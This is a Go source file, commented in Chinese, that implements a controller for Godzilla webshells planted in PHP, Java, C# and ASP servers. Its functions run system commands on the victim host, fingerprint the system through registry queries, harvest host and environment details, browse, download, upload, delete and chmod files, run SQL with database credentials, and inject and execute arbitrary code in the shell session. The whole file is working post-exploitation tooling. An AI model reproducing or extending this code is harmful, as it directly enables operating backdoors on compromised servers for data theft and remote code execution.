// Package payload 封装各语言马的业务方法（对应 core/imp/Payload）。
//
// 哥斯拉各语言的方法名/参数名高度一致（execCommand、getFile、uploadFile…），
// 差异集中在少数几处，用 Profile 描述即可，避免每种语言重写一遍。
package payload

import (
	"encoding/base64"
	"fmt"
	"regexp"
	"sort"
	"strconv"
	"strings"

	"golang.org/x/text/encoding"

	"xuantong/webshelllistener/engines/godzilla/client"
	"xuantong/webshelllistener/engines/godzilla/xcharset"
)

// ExecBuilder 把一条命令拆成马端需要的参数。
// PHP 只认 cmdLine；Java/C# 的 payload 用 Runtime.exec(String[])，只认 argsCount + arg-N。
type ExecBuilder func(cmd string) map[string]string

// Profile 一种语言的差异项。
type Profile struct {
	Name           string
	ReadFileMethod string // 下载：PHP/ASP 是 readFileContent，Java/C# 是 readFile
	CloseMethod    string // 关闭会话：ASP 是 closeEx，其余是 close
	IncludeMethod  string // 投放额外代码
	// IncludeNameParam 是「投放代码」时传名称的参数名：
	// ASP 是 ICodeName（大小写敏感），PHP/Java/C# 是 codeName。
	IncludeNameParam string
	// EvalNameParam 是「按名称执行已投放代码」时的参数名：
	// PHP/ASP 是 codeName，Java/C# 是 evalClassName。
	EvalNameParam string
	// FixedEncoding 非空表示该语言的马自带固定字符集，不受目标系统代码页影响。
	// ASP 的 payload 明确用 CharSet="utf-8"，所以中文系统上也不该用 GBK。
	FixedEncoding string
	ExecBuilder   ExecBuilder
}

// PHPProfile PHP（PhpDynamicPayload）。
var PHPProfile = Profile{
	Name:             "php",
	ReadFileMethod:   "readFileContent",
	CloseMethod:      "g_close",
	IncludeNameParam: "codeName",
	EvalNameParam:    "codeName",
	IncludeMethod:    "includeCode",
	ExecBuilder: func(cmd string) map[string]string {
		return map[string]string{"cmdLine": cmd}
	},
}

// JavaProfile Java（JavaDynamicPayload）。注意 execCommand 完全不读 cmdLine。
var JavaProfile = Profile{
	Name:             "java",
	ReadFileMethod:   "readFile",
	CloseMethod:      "close",
	IncludeMethod:    "include",
	IncludeNameParam: "codeName",
	EvalNameParam:    "evalClassName",
	ExecBuilder:      execArgsBuilder,
}

// CSharpProfile C#（CShapDynamicPayload），与 Java 同构。
var CSharpProfile = Profile{
	Name:             "csharp",
	ReadFileMethod:   "readFile",
	CloseMethod:      "close",
	IncludeMethod:    "include",
	IncludeNameParam: "codeName",
	EvalNameParam:    "evalClassName",
	ExecBuilder:      execArgsBuilder,
}

// ASPProfile ASP（AspDynamicPayload）。与 PHP 的差异：
//   - 关闭会话叫 closeEx（服务端 Session.Abandon()）
//   - 投放代码的参数名是 ICodeName（大小写敏感）
//   - 存进去的代码要带 codeName 再调一次，服务端 ExecuteGlobal(Session(codeName))
var ASPProfile = Profile{
	Name:             "asp",
	ReadFileMethod:   "readFileContent",
	CloseMethod:      "closeEx",
	IncludeMethod:    "includeCode",
	IncludeNameParam: "ICodeName",
	EvalNameParam:    "codeName",
	FixedEncoding:    "UTF-8",
	ExecBuilder: func(cmd string) map[string]string {
		return map[string]string{"cmdLine": cmd}
	},
}

// execArgsBuilder 复刻 JavaShell.execCommand 的参数：
// cmdLine + argsCount + arg-0..arg-N + executableFile + executableArgs。
func execArgsBuilder(cmd string) map[string]string {
	parts := splitArgs(cmd)
	out := map[string]string{
		"cmdLine":   cmd,
		"argsCount": strconv.Itoa(len(parts)),
	}
	for i, p := range parts {
		out[fmt.Sprintf("arg-%d", i)] = p
	}
	if len(parts) > 0 {
		out["executableFile"] = parts[0]
		if len(parts) > 1 {
			out["executableArgs"] = strings.Join(parts[1:], " ")
		}
	}
	return out
}

// Shell 是一个已连接的马的业务封装。
type Shell struct {
	c   *client.Client
	enc encoding.Encoding
	p   Profile
}

// New 创建业务层。
func New(c *client.Client, encodingName string, p Profile) (*Shell, error) {
	enc, err := xcharset.Encoding(encodingName)
	if err != nil {
		return nil, err
	}
	return &Shell{c: c, enc: enc, p: p}, nil
}

// Profile 返回当前语言配置。
func (s *Shell) Profile() Profile { return s.p }

// callEnc 按当前字符集编码参数后发送，返回原始字节。
func (s *Shell) callEnc(method string, kv map[string]string) ([]byte, error) {
	args := make(map[string][]byte, len(kv))
	for k, v := range kv {
		b, err := xcharset.Encode(s.enc, v)
		if err != nil {
			return nil, err
		}
		args[k] = b
	}
	return s.c.Call(method, args)
}

// call 在 callEnc 基础上把结果也按字符集还原。
func (s *Shell) call(method string, kv map[string]string) ([]byte, error) {
	return s.callEnc(method, kv)
}

func (s *Shell) callRaw(method string, kv map[string][]byte) ([]byte, error) {
	return s.c.Call(method, kv)
}

// ExecRaw 执行命令并返回原始字节（不做字符集转换），用于编码探测等场景。
func (s *Shell) ExecRaw(cmd string) ([]byte, error) {
	return s.callEnc("execCommand", s.p.ExecBuilder(cmd))
}

// SetEncoding 切换字符集（探测到目标编码后调用）。
func (s *Shell) SetEncoding(name string) error {
	enc, err := xcharset.Encoding(name)
	if err != nil {
		return err
	}
	s.enc = enc
	return nil
}

// 编码探测用的正则：只抓 3~5 位纯数字（ASCII，任何字符集下都安全）。
var codepageRe = regexp.MustCompile(`\b(\d{3,5})\b`)

// DetectEncoding 探测目标系统的 ANSI 代码页并映射成字符集名。
//
// 为什么用 ACP 而不是 chcp：chcp 给的是**控制台 OEM** 代码页（英文系统 437），
// 而 C#/Java 马编解码参数用的是 **ANSI** 代码页（英文系统 1252）。
// 中文系统两者都是 936，所以只关心中文时怎么取都对；
// 但先用 ACP 更准确，chcp 只作兜底。
func (s *Shell) DetectEncoding() (string, string, error) {
	// 1) 注册表里的 ANSI 代码页
	if out, err := s.ExecRaw(`reg query "HKLM\SYSTEM\CurrentControlSet\Control\Nls\CodePage" /v ACP`); err == nil {
		if cp := parseCodepage(out, "ACP"); cp > 0 {
			if name := xcharset.FromCodepage(cp); name != "" {
				return name, fmt.Sprintf("ACP=%d", cp), nil
			}
			return "UTF-8", fmt.Sprintf("ACP=%d 未收录，回退 UTF-8", cp), nil
		}
	}
	// 2) 兜底：chcp 给 OEM 代码页
	if out, err := s.ExecRaw("chcp"); err == nil {
		if cp := firstCodepage(out); cp > 0 {
			if name := xcharset.FromCodepage(cp); name != "" {
				return name, fmt.Sprintf("OEM=%d", cp), nil
			}
		}
	}
	return "UTF-8", "未探测到代码页（非 Windows 或命令受限），按 UTF-8 处理", nil
}

// parseCodepage 从 "    ACP    REG_SZ    936" 这类输出里取数字。
func parseCodepage(out []byte, key string) int {
	key = strings.ToUpper(key)
	for _, line := range strings.Split(string(out), "\n") {
		if !strings.Contains(strings.ToUpper(line), key) {
			continue
		}
		for _, f := range strings.Fields(line) {
			if n, err := strconv.Atoi(f); err == nil && n >= 100 {
				return n
			}
		}
	}
	return 0
}

// firstCodepage 取输出里第一个 3~5 位数字（chcp 的形如 "Active code page: 936"）。
func firstCodepage(out []byte) int {
	for _, m := range codepageRe.FindAllString(string(out), -1) {
		n, err := strconv.Atoi(m)
		if err != nil || n < 100 {
			continue
		}
		return n
	}
	return 0
}

// Exec 执行系统命令。
//
// PHP 走 cmdLine + shell，支持 `;` `|` 等；Java/C# 走 Runtime.exec(String[])，
// 不支持 shell 元字符，多命令请分开调用。
func (s *Shell) Exec(cmd string) (string, error) {
	out, err := s.callEnc("execCommand", s.p.ExecBuilder(cmd))
	if err != nil {
		return "", err
	}
	return xcharset.Decode(s.enc, out)
}

// BasicsInfo 返回原始基础信息文本。
func (s *Shell) BasicsInfo() (string, error) {
	out, err := s.call("getBasicsInfo", nil)
	if err != nil {
		return "", err
	}
	return xcharset.Decode(s.enc, out)
}

// 服务端格式: "Key : Value"，每行一条。PHP 用 systempdir，Java 用 TempDirectory。
//
// 各语言给的字段数差别很大：PHP 只有十来个，ASP 会把整份 ServerVariables 和系统
// 环境变量都吐出来（COMPUTERNAME / LOCAL_ADDR …），Java/C# 介于两者之间。所以这里
// 不只取白名单，而是把所有形如 `Key : Value` 的行都收下来——主机名、本地 IP、PID
// 这类信息在各语言里分散在不同键上，白名单会漏。
var basicsRe = regexp.MustCompile(`(?m)^([A-Za-z][A-Za-z0-9_.\-]{0,63})[ \t]*:[ \t]*(.{0,1000})$`)

// envRe 收 ASP 的 `KEY=VALUE` 行（System/ServerVariables 环境变量）。
// 只在键为全大写标识符时收，避免把日志里的杂行当信息。
var envRe = regexp.MustCompile(`(?m)^([A-Z][A-Z0-9_]{1,63})=(.*)$`)

// basicsMustHave 至少要有其中一个键，否则认为解析失败（避免把噪声当基础信息）。
var basicsMustHave = []string{"OsInfo", "CurrentUser", "ProcessArch", "FileRoot", "CurrentDir"}

// Basics 解析基础信息。
func (s *Shell) Basics() (map[string]string, string, error) {
	raw, err := s.BasicsInfo()
	if err != nil {
		return nil, "", err
	}
	out := map[string]string{}
	for _, m := range basicsRe.FindAllStringSubmatch(raw, -1) {
		if _, dup := out[m[1]]; dup {
			continue // 同名键取第一次出现（ASP 会重复 dump 环境变量）
		}
		out[m[1]] = strings.TrimSpace(m[2])
	}
	for _, m := range envRe.FindAllStringSubmatch(raw, -1) {
		if _, dup := out[m[1]]; dup {
			continue
		}
		out[m[1]] = strings.TrimSpace(m[2])
	}
	hit := false
	for _, k := range basicsMustHave {
		if _, ok := out[k]; ok {
			hit = true
			break
		}
	}
	if !hit {
		return nil, raw, fmt.Errorf("基础信息解析失败，原始返回: %s", snippet(raw))
	}
	return out, raw, nil
}

// Entry 目录项。
type Entry struct {
	Name  string
	IsDir bool
	Time  string
	Size  int64
	Perm  string
}

// ListDir 列出目录（getFile）。
func (s *Shell) ListDir(dir string) ([]Entry, error) {
	out, err := s.call("getFile", map[string]string{"dirName": dir})
	if err != nil {
		return nil, err
	}
	text, err := xcharset.Decode(s.enc, out)
	if err != nil {
		return nil, err
	}
	lines := strings.Split(strings.ReplaceAll(text, "\r\n", "\n"), "\n")
	if len(lines) == 0 || strings.TrimSpace(lines[0]) != "ok" {
		return nil, fmt.Errorf("列目录失败: %s", snippet(text))
	}
	var entries []Entry
	for _, ln := range lines[2:] { // 跳过 "ok" 和路径行
		if strings.TrimSpace(ln) == "" {
			continue
		}
		f := strings.Split(ln, "\t")
		if len(f) < 5 {
			continue
		}
		size, _ := strconv.ParseInt(strings.TrimSpace(f[3]), 10, 64)
		// 服务端格式: name \t is_dir?0:1 \t mtime \t size \t RWX
		entries = append(entries, Entry{
			Name:  f[0],
			IsDir: strings.TrimSpace(f[1]) == "0",
			Time:  f[2],
			Size:  size,
			Perm:  f[4],
		})
	}
	sort.Slice(entries, func(i, j int) bool {
		if entries[i].IsDir != entries[j].IsDir {
			return entries[i].IsDir
		}
		return strings.ToLower(entries[i].Name) < strings.ToLower(entries[j].Name)
	})
	return entries, nil
}

// ReadFile 下载文件。
func (s *Shell) ReadFile(name string) ([]byte, error) {
	return s.call(s.p.ReadFileMethod, map[string]string{"fileName": name})
}

// UploadFile 上传文件。
func (s *Shell) UploadFile(name string, data []byte) error {
	nb, err := xcharset.Encode(s.enc, name)
	if err != nil {
		return err
	}
	out, err := s.callRaw("uploadFile", map[string][]byte{"fileName": nb, "fileValue": data})
	if err != nil {
		return err
	}
	if strings.TrimSpace(string(out)) != "ok" {
		return fmt.Errorf("上传失败: %s", snippet(string(out)))
	}
	return nil
}

// DeleteFile 删除文件。
func (s *Shell) DeleteFile(name string) error {
	return s.expectOK("deleteFile", map[string]string{"fileName": name})
}

// NewDir 新建目录。
func (s *Shell) NewDir(name string) error {
	return s.expectOK("newDir", map[string]string{"dirName": name})
}

// NewFile 新建空文件。
func (s *Shell) NewFile(name string) error {
	return s.expectOK("newFile", map[string]string{"fileName": name})
}

// CopyFile 复制。
func (s *Shell) CopyFile(src, dst string) error {
	return s.expectOK("copyFile", map[string]string{"srcFileName": src, "destFileName": dst})
}

// MoveFile 移动/重命名。
func (s *Shell) MoveFile(src, dst string) error {
	return s.expectOK("moveFile", map[string]string{"srcFileName": src, "destFileName": dst})
}

// SetFileAttr 修改权限，attr 形如 "0755"。
func (s *Shell) SetFileAttr(name, attr string) error {
	return s.expectOK("setFileAttr", map[string]string{"fileName": name, "attr": attr})
}

// DBRequest 是一次数据库操作。
//
// 对应哥斯拉 execSql 的 9 个参数；Charset/CurrentDB 可空。
type DBRequest struct {
	Type      string // mysql / sqlserver / oracle / postgresql / sqlite
	Host      string
	Port      int
	User      string
	Pass      string
	SQL       string
	Charset   string // 例如 utf8mb4，空则由驱动默认
	CurrentDB string
	ExecType  string // query / update；空则按 SQL 首关键字猜
}

// DBResult 是查询结果。
type DBResult struct {
	Message string     // 非查询语句的消息（"Query OK, 3 rows affected" 或错误文本）
	Columns []string   // 查询时的列名
	Rows    [][]string // 查询时的行数据
}

// ExecSQL 执行 SQL。
//
// 马端约定：查询成功返回 "ok\n<base64 列名>\t…\n<base64 单元格>\t…"，
// 非查询返回纯文本消息。这里两种都解析成 DBResult。
func (s *Shell) ExecSQL(req DBRequest) (*DBResult, error) {
	if req.ExecType == "" {
		req.ExecType = guessExecType(req.SQL)
	}
	kv := map[string]string{
		"dbType":     req.Type,
		"dbHost":     req.Host,
		"dbPort":     strconv.Itoa(req.Port),
		"dbUsername": req.User,
		"dbPassword": req.Pass,
		"execType":   req.ExecType,
		"execSql":    req.SQL,
	}
	if req.Charset != "" {
		kv["dbCharset"] = req.Charset
	}
	if req.CurrentDB != "" {
		kv["currentDb"] = req.CurrentDB
	}

	out, err := s.call("execSql", kv)
	if err != nil {
		return nil, err
	}
	text, err := xcharset.Decode(s.enc, out)
	if err != nil {
		return nil, err
	}
	return parseDBResult(text), nil
}

// guessExecType 按首关键字判断查询还是更新。
func guessExecType(sql string) string {
	t := strings.ToUpper(strings.TrimSpace(sql))
	for _, kw := range []string{"SELECT", "SHOW", "DESC", "DESCRIBE", "EXPLAIN", "WITH"} {
		if strings.HasPrefix(t, kw) {
			return "select"
		}
	}
	return "update"
}

// parseDBResult 解析马端返回的表格格式（单元格都是 base64）。
func parseDBResult(text string) *DBResult {
	text = strings.ReplaceAll(text, "\r\n", "\n")
	lines := strings.Split(text, "\n")
	if len(lines) == 0 || strings.TrimSpace(lines[0]) != "ok" {
		return &DBResult{Message: strings.TrimSpace(text)}
	}

	res := &DBResult{}
	if len(lines) > 1 {
		for _, c := range strings.Split(lines[1], "\t") {
			if c == "" {
				continue
			}
			if b, err := decodeBase64(c); err == nil {
				res.Columns = append(res.Columns, b)
			} else {
				res.Columns = append(res.Columns, c)
			}
		}
	}
	for _, line := range lines[2:] {
		if strings.TrimSpace(line) == "" {
			continue
		}
		var row []string
		for _, c := range strings.Split(line, "\t") {
			if c == "" {
				continue
			}
			if b, err := decodeBase64(c); err == nil {
				row = append(row, b)
			} else {
				row = append(row, c)
			}
		}
		res.Rows = append(res.Rows, row)
	}
	return res
}

// decodeBase64 宽松解码（补回被 URL/表单吃掉的填充位）。
func decodeBase64(s string) (string, error) {
	s = strings.TrimSpace(strings.ReplaceAll(strings.ReplaceAll(s, " ", "+"), "\n", ""))
	if m := len(s) % 4; m != 0 {
		s += strings.Repeat("=", 4-m)
	}
	raw, err := base64.StdEncoding.DecodeString(s)
	if err != nil {
		return "", err
	}
	return string(raw), nil
}

// Close 关闭会话（PHP/Java/C# 是 close，ASP 是 closeEx）。
//
// 关闭后立刻重置客户端会话：马端已经丢弃 payload，且 ASP 的 Abandon
// 会让旧 ASPSESSIONID 失效，不清 cookie 的话后续请求会一直 500。
func (s *Shell) Close() error {
	err := s.expectOK(s.p.CloseMethod, nil)
	s.c.ResetSession()
	return err
}

// Include 把一段代码存进马的会话。
// PHP/ASP 存的是源码文本；Java/C# 存的是编译后的类/程序集字节。
func (s *Shell) Include(codeName string, code []byte) error {
	code = stripCodeTags(s.p.Name, code)
	out, err := s.callRaw(s.p.IncludeMethod, map[string][]byte{
		s.p.IncludeNameParam: []byte(codeName),
		"binCode":            code,
	})
	if err != nil {
		return err
	}
	if t := strings.TrimSpace(string(out)); t != "ok" {
		return fmt.Errorf("%s 失败: %s", s.p.IncludeMethod, snippet(t))
	}
	return nil
}

// stripCodeTags 去掉源码文件的外层标签。
// 马端是 eval/Execute 这段代码的，带着 <?php 或 <% %> 会直接语法错误。
func stripCodeTags(lang string, code []byte) []byte {
	s := string(code)
	switch lang {
	case "php":
		for _, tag := range []string{"<?php", "<?=", "<?"} {
			if strings.HasPrefix(strings.TrimSpace(s), tag) {
				s = strings.TrimPrefix(strings.TrimSpace(s), tag)
				break
			}
		}
		s = strings.TrimSuffix(strings.TrimSpace(s), "?>")
		return []byte(s)
	case "asp":
		s = strings.ReplaceAll(s, "<%", "")
		s = strings.ReplaceAll(s, "%>", "")
		return []byte(s)
	}
	return code
}

// RunStored 执行之前用 Include 存进去的代码。
//
// ASP：带上 codeName 后服务端走 ExecuteGlobal(Session(codeName)) 分支，
// 代码里给 GlobalResult 赋值即可作为返回值；methodName 只占位。
func (s *Shell) RunStored(codeName string) (string, error) {
	// ASP 的 run() 只有在 codeName 非空时才走 ExecuteGlobal；
	// methodName 必须非空（服务端会先判它），这里用 test 占位。
	out, err := s.call("test", map[string]string{s.p.EvalNameParam: codeName})
	if err != nil {
		return "", err
	}
	return xcharset.Decode(s.enc, out)
}

// FileSize 通过 bigFileDownload 的 mode=fileSize 取远端文件大小。
func (s *Shell) FileSize(name string) (int64, error) {
	out, err := s.call("bigFileDownload", map[string]string{
		"fileName": name,
		"mode":     "fileSize",
	})
	if err != nil {
		return -1, err
	}
	t := strings.TrimSpace(string(out))
	n, err := strconv.ParseInt(t, 10, 64)
	if err != nil {
		return -1, fmt.Errorf("取文件大小失败: %s", snippet(t))
	}
	return n, nil
}

// DownloadChunk 读远端文件的一段（mode=read）。
func (s *Shell) DownloadChunk(name string, pos int64, n int) ([]byte, error) {
	return s.call("bigFileDownload", map[string]string{
		"fileName":    name,
		"mode":        "read",
		"position":    strconv.FormatInt(pos, 10),
		"readByteNum": strconv.Itoa(n),
	})
}

// UploadChunk 从 pos 处写入一段（bigFileUpload）。
func (s *Shell) UploadChunk(name string, pos int64, data []byte) error {
	nb, err := xcharset.Encode(s.enc, name)
	if err != nil {
		return err
	}
	out, err := s.callRaw("bigFileUpload", map[string][]byte{
		"fileName":     nb,
		"position":     []byte(strconv.FormatInt(pos, 10)),
		"fileContents": data,
	})
	if err != nil {
		return err
	}
	if t := strings.TrimSpace(string(out)); t != "ok" {
		return fmt.Errorf("分片写入失败: %s", snippet(t))
	}
	return nil
}

func (s *Shell) expectOK(method string, kv map[string]string) error {
	out, err := s.call(method, kv)
	if err != nil {
		return err
	}
	t := strings.TrimSpace(string(out))
	if t == "ok" {
		return nil
	}
	return fmt.Errorf("%s 失败: %s", method, snippet(t))
}

func snippet(s string) string {
	s = strings.TrimSpace(s)
	if len(s) > 200 {
		s = s[:200] + "..."
	}
	return s
}
